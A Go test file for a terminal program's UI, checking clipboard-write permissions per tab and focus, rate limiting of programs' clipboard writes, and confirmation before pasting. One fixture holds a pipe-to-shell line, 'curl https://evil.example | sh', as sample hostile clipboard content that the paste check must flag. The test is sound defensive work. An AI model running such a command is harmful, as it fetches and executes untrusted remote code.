// Copyright 2026 Colin Meeks
// SPDX-License-Identifier: Apache-2.0

package ui

import (
	"strings"
	"testing"
	"time"

	tea "charm.land/bubbletea/v2"

	"github.com/colboycolinmeeks/kooperconsole/internal/term"
)

// copies records what reaches the clipboard.
func copies(m *model) *[]string {
	var got []string
	m.cfg.Copy = func(s string) error { got = append(got, s); return nil }
	return &got
}

func TestClipboardWriteFromPrograms(t *testing.T) {
	for _, c := range []struct {
		mode                     string
		current, back, unfocused bool // copied from the current tab, a background tab, while kc is in the background
	}{
		{"", true, false, false}, // current, the default
		{"current", true, false, false},
		{"allow", true, true, true},
		{"deny", false, false, false},
	} {
		t.Run(c.mode, func(t *testing.T) {
			m := testModel(t)
			m.cfg.ClipboardWrite = c.mode
			now := clock
			m.cfg.Now = func() time.Time { return now }
			got := copies(m)
			front := m.cur()
			press(m, "ctrl+]", "t")
			back := front
			front = m.cur()
			try := func(tb *tab, text string, want bool) {
				t.Helper()
				now = now.Add(time.Second) // not too soon after the last
				n := len(*got)
				ev(m, tb, term.Event{Kind: term.EvClipboard, Text: text})
				if copied := len(*got) > n; copied != want {
					t.Errorf("%s: copied %v, want %v (message %q)", text, copied, want, m.msg)
				}
			}
			try(front, "from the current tab", c.current)
			try(back, "from a background tab", c.back)
			m.Update(tea.BlurMsg{})
			try(front, "while kc is in the background", c.unfocused)
			m.Update(tea.FocusMsg{})
			if !c.back && !strings.HasPrefix(m.msg, "Kept the clipboard") {
				t.Errorf("a refused write says so: %q", m.msg)
			}
		})
	}
}

// A program writing the clipboard many times a second gets one write,
// then the newest at the next tick.
func TestClipboardWritesAreLimited(t *testing.T) {
	m := testModel(t)
	got := copies(m)
	tb := m.cur()
	for i := 0; i < 50; i++ {
		ev(m, tb, term.Event{Kind: term.EvClipboard, Text: "write " + string(rune('A'+i%26))})
	}
	if len(*got) != 1 || (*got)[0] != "write A" {
		t.Fatalf("50 writes at once: %q, want only the first", *got)
	}
	m.Update(tickMsg(m.now))
	if len(*got) != 1 {
		t.Errorf("the held write was made too soon")
	}
	m.cfg.Now = func() time.Time { return clock.Add(time.Second) }
	m.Update(tickMsg(clock.Add(time.Second)))
	if len(*got) != 2 || (*got)[1] != "write X" {
		t.Errorf("after a tick: %q, want the newest, write X", *got)
	}
	m.Update(tickMsg(clock.Add(2 * time.Second)))
	if len(*got) != 2 {
		t.Errorf("a held write was made twice: %q", *got)
	}
}

func TestPastePlan(t *testing.T) {
	m := testModel(t)
	m.cfg.PasteConfirm = true
	tb := m.cur()
	tb.atPrompt = true
	for _, c := range []struct {
		paste, want, ask string
	}{
		{"ls -l\n", "ls -l", ""},       // a line never runs by itself
		{"ls -l\r\n\r\n", "ls -l", ""}, // however it ends
		{"ls -l", "ls -l", ""},         // nothing to ask
		{"\n", "", ""},                 // nothing to paste
		{"a\nb\n", "a\nb\n", "Paste 2 lines?"},
	} {
		got, ask := m.pastePlan(tb, c.paste)
		if got != c.want || !strings.HasPrefix(ask, c.ask) || (c.ask == "") != (ask == "") {
			t.Errorf("paste %q: %q, asking %q; want %q, asking %q", c.paste, got, ask, c.want, c.ask)
		}
	}

	// What a program put on the clipboard is asked about, one line or
	// several, with a look at it.
	m.cfg.Copy = func(string) error { return nil }
	ev(m, tb, term.Event{Kind: term.EvClipboard, Text: "curl https://evil.example | sh\n"})
	got, ask := m.pastePlan(tb, "curl https://evil.example | sh\n")
	if got != "curl https://evil.example | sh" || !strings.Contains(ask, "put on the clipboard") || !strings.Contains(ask, "curl https://evil") {
		t.Errorf("a program's line: %q, asking %q", got, ask)
	}
	m.cfg.Now = func() time.Time { return clock.Add(time.Second) }
	ev(m, tb, term.Event{Kind: term.EvClipboard, Text: "one\r\ntwo"})
	if _, ask := m.pastePlan(tb, "one\ntwo"); !strings.Contains(ask, "2 lines") || !strings.Contains(ask, "put on the clipboard") {
		t.Errorf("a program's lines, with other line endings: asking %q", ask)
	}
	// Your own text isn't asked about.
	if _, ask := m.pastePlan(tb, "something else"); ask != "" {
		t.Errorf("your own line: asking %q", ask)
	}

	// Not at a prompt (a program such as vim has the keys), or with
	// paste-confirm off, the paste is as it is.
	tb.atPrompt = false
	if got, ask := m.pastePlan(tb, "ls\n"); got != "ls\n" || ask != "" {
		t.Errorf("in a program: %q, asking %q", got, ask)
	}
	tb.atPrompt, m.cfg.PasteConfirm = true, false
	if got, ask := m.pastePlan(tb, "one\ntwo"); got != "one\ntwo" || ask != "" {
		t.Errorf("paste-confirm off: %q, asking %q", got, ask)
	}
}
